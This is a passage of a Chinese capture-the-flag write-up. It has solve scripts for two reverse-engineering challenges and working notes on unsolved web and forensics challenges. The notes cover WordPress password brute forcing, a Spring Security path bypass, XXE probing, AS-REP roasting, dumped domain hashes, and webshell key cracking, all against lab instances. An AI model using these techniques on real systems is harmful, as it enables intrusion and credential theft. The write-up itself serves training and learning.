    return (x + signed(0xABCDEF01, 32)) & 0xFFFFFFFE


def native_step(x, so):
    power, output_scale, one, log_scale, minus_one, exp_scale, \
        log_factor, input_scale = struct.unpack_from("<8d", so, 0x580)

    mixed = x * 0x1F2E3D4C + 0x6A7B8C9D
    y = ((mixed >> 8) ^ mixed) & MASK32
    value = math.exp(math.log(abs(y * input_scale) + one) * power)
    a = int((value + minus_one) * exp_scale) & MASK32

    b = ((a << 13) ^ a) & MASK32
    c = ((b * 0xFEDCBA98) ^ (b >> 17)) & MASK32
    z = (c & 0x3FFFFFFF) ^ ((c << 11) & 0x7FFFF800)
    return int(math.log(abs(z * log_scale) + one) * log_factor * output_scale)


path = Path(sys.argv[1])
if path.suffix.lower() == ".apk":
    apk = path.read_bytes()
else:
    with zipfile.ZipFile(path) as archive:
        apk = archive.read("shadow.apk")

with zipfile.ZipFile(io.BytesIO(apk)) as archive:
    so = archive.read("lib/x86_64/libshadow.so")

cert = signing_certificate(apk)
x = java_step(1_000_000_000)
n = native_step(x, so)
digest = hashlib.sha256(f"{n}{cert.hex()}".encode("ascii")).hexdigest()

print(f"c(J) = {x}")
print(f"JNI  = {n}")
print(f"flag{{{digest}}}")
```

#### 5 输出

```text
c(J) = 4168374164
JNI  = 97113156731
flag{7c52dc15281ff00e26df795f873fc4b984621e6a2de64f22c85fd2f24c63068b}
```

#### 6 踩过的坑

- **"META-INF 里没有 `CERT.RSA`"不等于是"没签名"**。v1 签名才在 `META-INF`，v2/v3 在 APK Signing Block。判断有没有签名要看中央目录前 16 字节是不是 `APK Sig Block 42`。我一开始就栽在这里，直接下了"离线不可复算"的错结论。
- DEX 手工解析三连坑：`class_def_item` 的 `class_data_off` 是**第 7 个字段**（偏移 24）；`encoded_method` 的 `method_idx_diff` 是**差分**要累加；`class_data` 四个 uleb 之后要先跳过 `static_fields + instance_fields`（每项两个 uleb）。任一处错，反出来的都是别人的方法。
- 指令宽度表：`const-wide/32` 是 **3** 个 16 位单元、`const-wide` 是 5 个。一律当 1 个会让整段错位——我一开始把 `0x3b9aca00` 读成了 `-13824`，完全看不出阈值是十亿。
- `35c` 的寄存器排布：`unit2` 里是 `F|E|D|C`（C 取低字节低四位），按 `C,D,E,F,G` 读才对；读错会把 `c(long)` 看成"三个单寄存器参数"。
- 用无符号乘、或漏掉 `(y + 0x3ADE68B1) & 0xFFFFFFFF`，`c(1e9)` 会算成 `7842366327678588820`（正确是 `4168374164`），差一个数量级，后面全错。
- `log` / `exp` 那一串不是加密：`exp(k·log(x)) = x^k`，只是把一次乘法拆成可逆变换。真正有信息量的是常量与截断点。

### reverse 第2题 · 43802.mrp —— 藏在 game.ext 里的 gzip + Base64

**Flag**：`flag{2e7340d301db4794953f598c789f74dd}`

#### 一句话公式

```text
game = gunzip( mrp[0x1F06D : 0x1F06D + 0xBB81] )
flag = base64decode( game[0xA9CC : 到下一个 0x00 ] )
```

全程静态提取，不需要 MRP 模拟器。

#### 1 判格式与目录表

附件 `43802.mrp`（205,275 B）。`zipfile` 打不开、不是 PE/ELF/DEX，头 16 字节已经把身份说清楚了：

```text
0000  MRPG                      魔数
0004  06 04 00 00  -> 0x406     版本
0008  db 21 03 00  -> 0x321DB   正好等于文件大小 205,275
000c  f0 00 00 00  -> 0xF0      目录表起始偏移
0010  "optggs.mrp"              入口包名（NUL 结尾）
```

这是**杭州斯凯（Starnest）的 MRP 手机游戏包**，跑在功能机 MRP 虚拟机上。目录项布局是 `uint32 名字长度` + `名字（含 NUL）` + `uint32 偏移` + `uint32 大小` + `uint32 保留`，偏移/大小相对整包起点，共 30 项：

```python
p = 0xF0
while p < 0x400:
    ln = u32(p); p += 4
    name = d[p:p+ln].rstrip(b"\x00").decode(); p += ln
    off, size, res = struct.unpack_from("<III", d, p); p += 12
```

其中关键项：

| 文件 | 偏移 | 大小 | 说明 |
|---|---|---|---|
| `start.mr` | 0x41F | 1,135 | VM 字节码（低分辨率） |
| `start.mr` | 0x991 | 1,392 | VM 字节码（高分辨率，同名两份） |
| `mrc_loader.ext` | 0x8A5 | 219 | 运行时装载器 |
| **`game.ext`** | **0x1F06D** | **48,001 = 0xBB81** | **flag 就在这里** |
| `cfunction.ext` | 0x2E134 | 16,551 | C 函数扩展 |
| `verdload.ext` | 0x2AC03 | 13,595 | 资源/版本装载 |
| `advbar.ext` | 0x136F1 | 41,037 | 广告条 |
| `skyfont.ext` | 0x1D752 | 4,416 | 字库 |
| 其余 | … | … | 19 个 `.bmp` + 1 个 `.mid` |

#### 2 game.ext 其实是 gzip

`game.ext` 的头两字节是 `1F 8B`——gzip。直接按 gzip 解（`zlib.decompress(..., wbits=31)`），48,001 字节解出 **70,940 字节**。

这也解释了为什么"对整个包 `strings` 只看到资源名"：真正的数据是压缩流，明文搜索和哈希撞库都不可能命中。

#### 3 解压流里的 Base64

解压出来的数据在偏移 `0xA9CC` 处开始是一段 Base64，开头是 `ZmxhZ3...`——`ZmxhZw==` 正是 `flag{` 的 Base64。读到下一个 `0x00` 截断，`base64.b64decode(..., validate=True)` 即为答案。

#### 4 复现脚本与输出

```python
import base64
import sys
import zipfile
import zlib

with zipfile.ZipFile(sys.argv[1]) as archive:
    mrp = archive.read("43802.mrp")

offset = 0x1F06D
size = 0xBB81
game = zlib.decompress(mrp[offset:offset + size], wbits=31)
encoded = game[0xA9CC:].split(b"\0", 1)[0]

print(base64.b64decode(encoded, validate=True).decode("ascii"))
```

```text
$ python solve.py 7f504ff83c7a48ce91f75edc00f4c1da.zip
flag{2e7340d301db4794953f598c789f74dd}
```

顺手记一个自洽性校验：`0x1F06D + 0xBB81 = 0x2ABEE`，正好落在 `verdload.ext`（0x2AC03）之前，长度与目录表一致。

#### 5 踩过的坑

- 一上手把它当"国产功能机 VM 包，flag 只能在 VM 运行时拼出来"，于是去查 `mrpoid` 的操作码表、准备反汇编 `start.mr`——方向错。`.ext` 不是"原生代码扩展"，它可以是**压缩过的数据容器**。正确第一步是对每个 entry 做魔数嗅探（`1F 8B` / `PK` / `BZh` / `7z` / `BM`），而不是先判"这是字节码，只能动态跑"。
- 对整包、头部、两份 `start.mr`、以及整包扫出的 10,260 条可打印串做 MD5/SHA-256 撞库，全部不命中——因为 flag 是 gzip 流里的 Base64，明文层面根本不存在这串字符。这个"全不命中"应当被读成"该换容器层了"的信号，而不是"flag 不在这里"。
- `start.mr` 扫不出可读串是**正常**的（纯 VM 字节码），不要因此认为包被加密。
- 目录里的偏移/大小是相对整包起点，不是相对某个基址；`game.ext` 的 48,001 同时出现在目录表和第 1 节里算出的 `0xBB81`，两者一致才敢往下解。

## 未解题目与线索

这几题没做出来，但过程有可复用的东西，一并记下来。

### Web · w0rdpr3ss（400PT）

WordPress 7.0.1 / PHP 8.3.32 / nginx，实例 `http://172.16.94.10:53056/`。

已排除：公开内容全扫无 flag；`/flag*`、`/readflag` 软 404；`wp-config.php`、`.bak`、`.log`、`.sql`、`.swp` 全 403；注册关闭、仅 1 个作者；148 条常见口令 × 3 个用户名经 `system.multicall` 全失败；XML-RPC 的 `demo.*` 方法是官方示例。

最强线索：站点注册了自定义 REST 命名空间 `wp-abilities/v1`（Abilities API），只有 `core/get-site-info`、`core/get-environment-info` 两个只读端点，匿名调用 401。判断 flag 在容器环境变量里，靠 `get-environment-info` 读取，卡点必须有登录态。

**收官复核（15:37）**：两个能力匿名一律 401 `rest_ability_cannot_execute`；`get-environment-info` 连 input schema 都没有（带任何 input 返回 `ability_missing_input_schema`）；非 GET 一律 405「Read-only abilities require GET method」。路由变形全试过——大小写、尾斜杠、`%2f`、`/wp-json/index.php?rest_route=`、`HEAD`/`OPTIONS`、`POST + _method=GET`（405 消失但仍 401）、`_method=OPTIONS`（只回路由 schema）、`TRACE`/任意方法（404）。能力名枚举约 600 个，除这两个外全 404。

身份面：站点只有一个用户 `administrator`（`admin`、`guliujia` 均 not registered）；`administrator` × 自定义 90 组 + rockyou top10000 全错（`system.multicall` 爆破链路本身已验证有效）。`admin-ajax.php` 的 20 个 nopriv action 全 400；`lostpassword` 报邮件不可用；Application Passwords 501 关闭；`users/1?context=edit`、`media`、`comments`、`pages?status=any` 全 `rest_no_route`。目录 oracle 显示 `akismet` 存在、`wp-abilities`/`abilities-api` 这类目录不存在（403=存在、301=不存在）；`../../`、`%2e%2e`、`..%2f` 穿越读 `wp-config.php`/`debug.log` 全 403/400。`wp-config-sample.php` 500 Database Error，`repair.php` 未开，`hello.php` 200 空执行。结论：必须有任意有效登录态才谈得上执行能力，而管理员口令不在常用字典、也没有未授权的 REST/XML-RPC/admin-ajax 入口。

### Web · 比赛报名平台（400PT）

Spring Boot 3 + Spring Security，实例 `http://172.16.94.10:55749/`。

`/import` 403，`/import/`（带尾斜杠）可以执行，是典型的 Spring Security 路径匹配绕过。能收 xlsx（字段名固定 `file`），但任何合法表格都返回「已录入系统 0 条记录」。`/view` 403，`/login` 无映射，没有可用登录接口。

5000 行耗时从 0.10s 涨到 0.43s，说明行确实被遍历了，怀疑表头 DTO 名不匹配或入库约束失败。下一步是爆破报名表表头、或 xlsx XXE 读 `/flag`。

**收官复核（15:36）**：这两条下一步都做完了，都是否定的，而且都有对照实验，不是"试了没反应"。

- **全站路由只有 4 条**：OPTIONS 枚举确认只有 `/index.html`、`POST /import/`、`GET /view/`、`/error`；`/export /download /upload /register /list /query /search /admin /api /actuator /login /template` 以及 34 个嵌套路径全 404。
- **`/view/` 匿名恒 400**：约 200 个参数名 × 合法格式值（8 位工号/手机/身份证/SQLi 串）、20+ 组 Cookie、24+ 个 Header、multipart part、15 组双参数组合全部 400；`/view/1..3000` 并发扫描也全 400，`/view/10001-10012` 才 404。也就是说 400 不是"ID 不存在"，而是匿名下任何请求都 400——`/view/` 依赖一次成功导入建立的会话。
- **表头/结构穷举全 0 条**：140 列候选表头 shotgun（数据行全填值）、48 组 sheet×表头矩阵、行偏移 1..8、带标题行版、键值纵排、sheet 名=工号、双 `file` part、CSV/JSON、filename 穿越、标准 sharedStrings 版、数字/布尔/空表头——全部「已录入系统 0 条记录」；单元格里塞 `'` 也不引发 SQL 错误。
- **XXE 被对照实验否掉**：`file:///nope_zzz` 这样的不存在路径也返回 200 而不是 500，说明外部实体根本没展开；反过来 100 KB 单元格能触发 500，证明异常确实会上抛——所以"200 且 0 条"就是真的没解析出实体，不是静默失败。
- 静态资源越界被 `PathResourceResolver` 拒绝（500），`%2F`/`..;/` 变体被 Tomcat 400；`/flag*` 等 20 条静态路径全 404。

结论：`/import/` 尾斜杠绕过是真的，但它是黑盒空转——行解析完被全部丢弃，从未到达 insert，而 `/view/` 又必须有成功导入的会话。两条线互相咬死。

### misc · EzAD（400PT）

Kerberos / WinRM 流量分析。

已打通：第 8 帧 `Zhao` 无预认证 → AS-REP roast → `hashcat -m 18200` + rockyou 出密码 `mysticsushi`（NT hash `96d6054a267c3e84eec50eb8bbdce834`）→ 用自写纯 Python MD4 调 `winrm_decrypt.py` 解开全部 110 条 5985 消息 → 攻击者执行 `ntdsutil ifm` + `gosecretsdump`，明文得到完整 NTDS 哈希（Administrator `bcc0fed89c17f6f5bbc5adccc885353b`、krbtgt 及全部用户）。另外 SMB3（dialect 0x0300）也用 session key `4f613576454b5a7731504b3447426c59` 解出了 50 帧 atsvc RPC。

卡在最后一步：`flag.zip` 是 store + ZipCrypto，42 字节明文，Zhao/Operator 明文、全部 NTDS 哈希与 AES/DES 键、常见口令都试过，未解开。下一步应该用 bkcrack 已知明文攻击——store 模式只需要 12 字节已知明文，而本场 flag 前缀 `flag{` 是已知的。

**收官复核（15:29）**：先纠正上段最后一句——bkcrack 要的是**≥12 字节连续已知明文**，`flag{` 只有 5 字节（尾部 `}` 又不连续），差 6 字节，所以"前缀已知就够了"这个判断是错的，那条路当时并没跑通。

这轮把能挖的都挖完了：

- **硬件级线索**：`flag.txt` 明文 **42 字节** = `flag{` + 36 字符 + `}`（与 UUID 等长），而 zip 头里的 **CRC32 = `0xcd990a9d` 是未加密字段**——这意味着任何 42 字节候选都能用 `zlib.crc32(x) & 0xffffffff == 0xcd990a9d` 一秒离线验真，不需要口令。抓包里两个快照 GUID 拿去当 UUID 试过，CRC 分别是 `0xc0117b21`、`0x5af7a5a4`，都不匹配。
- **SMB3 解密结果没有惊喜**：用 session key 解出来的明文只有 atsvc RPC 与 NTLMSSP 握手（`MANAGER` / `DC01.manager.htb` / user=`Lin` / 机器串 `qGbIdJEzL8f`），没有任何文件传输，也没有 flag 内容。
- **字典全空**：rockyou 14.3M、pw-pwdb-top10M、中文常见口令、pw-top1M、cn-md5-plaintexts 等全部零命中；又用 WinRM/NTDS/SMB3 里出现过的全部 60,353 个 token 生成了 131.6 万条口令（含大小写与常见后缀）依然零命中；`mysticsushi`、会话密钥、`qGbIdJEzL8f` 的二进制组合 2,136 条也零命中。
- **全文搜索**：对 pcapng、WinRM 明文、SMB3 明文等全部产物搜 `flag{`、base64 `ZmxhZ3`、hex `666c6167`，零命中。
- **一条可复用的工具教训**：第一版的 12 字节头快筛有假阴性——ZipCrypto 的 bit0 与 bit3 使用的 check byte 规则不同，在自测包上会误杀正确口令；改成纯 CRC + 前缀校验、并用「42 字节明文 + 口令 SECRET123」的 7z 加密包做正反向端到端验证之后，才敢相信跑空的结果。凡是"字典跑空"的结论，都要先确认校验器本身没把答案筛掉。

结论：口令不来自任何字典、也不来自这台机器上的任何字符串，剩下只有"作者侧来源"（Bandizip 打包留下的 `0x4453` "SD" 99 字节私有扩展字段是唯一残留线索）或补充已知明文这两条路。

### misc · f1ndflag（200PT）

DVWA v1.9 布尔盲注流量：886 组 `POST /store/cookie-input.php` 把 payload 写进 cookie，再由 `GET /store/` 回显。200 + `User ID exists` 为真，404 + `User ID is MISSING` 为假。

按「阈值序列 + 布尔状态码」还原出 users 表：`1337` / `admin` / `flag1` / `gordonb`。`admin` 口令还原为 `5f4dcc3b5aa765d61d8327deb882cf99`，正是 `md5("password")`，方法自校验通过。`flag1` 的口令还原为 `flag{34rdf3f43f4f34`——只有 19 个字符，末尾没有 `}`，第 20 位探测越界返回空串，说明字段确实到第 19 位结束。

这是本场唯一一个有强候选但没提交的题：严格按磁盘证据只能得到 19 字符原值，补 `}` 属于推测，而提交次数限制未知，宁可放过。

**收官复核（15:38）**：赛后拿去验证，两种形态都是错的——这串是**诱饵**，不是答案。

用**二分决策树反推**做了独立复核：sqlmap 的阈值序列本身唯一决定字符（区间 `[lo,hi]`、`mid=(lo+hi)//2`、`c>mid` 为真则 `lo=mid+1` 否则 `hi=mid`，直到 `lo==hi`），所以那 61 个缺失的响应码根本不用猜——能生成完全相同阈值序列的字符就是唯一解。结果与上一轮逐字符相同，并且用同一套模型还原 `admin` 的口令得到 `5f4dcc3b5aa765d61d8327deb882cf99`（= `md5("password")`）32 位全对，方法自证。第 20 位 `>47` 与 `>1` 双 404、`MID(str,20,1)` 返回空串，字段长度确实只有 19。

所以"字段值 = 那 19 字符"这件事是对的，但那个字段不是 flag。真 flag 只可能在两处，而这两处在抓包里都没有可取的数据：

- **`/uploads/b.php` 的冰蝎通信**：那个 197,868 B 的对象是**响应体**（`HTTP/1.1 200` + `Transfer-Encoding: chunked` + `Content-Encoding: gzip` + `X-Powered-By: PHP/5.5.9-1ubuntu4.25`），首个 chunk 之后紧跟 `1f 8b 08 00`。

  这一层后来被完整打通了，也顺手推翻了「抓包缺段」这个错结论：把流 1943 的 **72 个服务端段按 `tcp.seq` 排序 + 位图去重**，拼出 **102,255 字节且零缺口**；chunked 按 18 块（7977 / 4096×5 / 8192… / 3787）解析得 payload 101,876 B，**一次 gunzip 就成功**，得到 197,868 B（与 gzip 尾 `ISIZE` 完全吻合）。上一轮报 `invalid distance too far back` 的真因不是缺段，而是 **dechunk 时漏跳了每块尾部的 CRLF**（2 字节）——差一个字节，deflate 就炸。

  解压结果 197,868 个字符 **100% 落在 base64 字符集** → 解码得 **148,400 字节密文**（16 字节对齐）。分块统计判定模式：**9,275 个 16 B 块只有 4,719 个唯一值、单块最高重复 194 次**——CBC 不可能产生这种重复，**只能是 AES-ECB**。对照本机冰蝎 4.1 的 `TransProtocol.default_aes`（`base64_encode(openssl_encrypt($data,"AES-128-ECB",$key,OPENSSL_PKCS1_PADDING))`，注意那个常量值 2 对 `openssl_encrypt` 实际是 **`OPENSSL_ZERO_PADDING`**，明文用 NUL 补齐而不是 PKCS7），发现上一轮爆破的判定门限把「末块必须满足 PKCS7」当成必要条件，会把正确 key 直接丢掉——修掉后重跑。

  重跑规模：约 **1.7 亿候选**（rockyou 14.3M、pw-pwdb-top10M、pw-cn-top1M、规则变异 262 万、纯数字 0–1e8、定向清单）× **7 种 key 派生** × **3 种模式** × **AES-128/256**，全部为负（stage1 命中的子集做全量解密后，可打印率最高 0.394，与随机值 0.39 无异）。4 个请求体 base64 解码后长度 1,728 / 3,360 / 3,120 / 3,136，**全部是 16 的整数倍**——上一轮说「6,276 字节那个不是 16 倍数」是把 base64 编码后的长度当成了密文长度，已更正。

  另外全包搜 `$key` / `openssl_decrypt` / `session_start` / `eval(` / `<?php` / `$_POST` **零命中**，即马的源码不在流量里（对比 misc 第 2 题哥斯拉马的源码是明文躺在 cookie 里的），也没有任何 v1 式 `?pass=` 明文取 key 的机会。
- **`users` 表第 4 行之后、以及 `user_book` 的数据**：抓包里完全没有探针（`count` 还原首位是 `6`，说明行数不止 4），取不到。

分段也核实过：合并后的 `att.pcapng` 只有 **1 个 SHB**（合并工具只写了一个 section），按 >120 s 间隔切成 3 段——段 A 是 1,772 个 DVWA 盲注请求、段 B 是 6 个静态资源、段 C 是 4 个冰蝎请求；全抓包的 host 只有 `123.56.176.94` 一个，路径只有那三类，不存在隐藏主机或隐藏路径。


使用Polystrata架构  qwen3.8-flash-next  256K上下文 
